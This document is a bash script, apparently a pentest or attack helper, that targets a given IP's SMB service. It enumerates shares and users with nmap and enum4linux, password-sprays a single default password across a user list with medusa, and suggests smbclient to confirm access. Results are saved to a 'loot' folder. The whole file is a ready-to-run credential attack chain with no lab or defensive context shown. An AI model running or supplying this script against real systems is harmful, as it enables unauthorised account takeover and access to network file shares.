#!/usr/bin/env bash
set -euo pipefail

if [ "$#" -lt 1 ]; then
  echo "usage: $0 <target-ip> [users-file] [password]" >&2
  exit 1
fi

target="$1"
users="${2:-wordlists/users.txt}"
spray_password="${3:-Welcome1}"
out_dir="loot"
mkdir -p "$out_dir"

echo "[*] Step 1 - SMB enumeration (nmap)"
sudo nmap -p 139,445 --script smb-os-discovery,smb-enum-shares,smb-enum-users \
  "$target" -oN "$out_dir/smb_enum.txt"

echo "[*] Step 2 - enum4linux"
enum4linux -a "$target" | tee "$out_dir/enum4linux.txt" >/dev/null || true

echo "[*] Step 3 - password spraying one password across users"
medusa -h "$target" -U "$users" -p "$spray_password" -M smbnt \
  -O "$out_dir/medusa_smb_spray.log"

echo "[*] Step 4 - validate access with smbclient (fill in a found user)"
echo "    smbclient -L //$target -U <user>"

echo "[*] Results in $out_dir/"
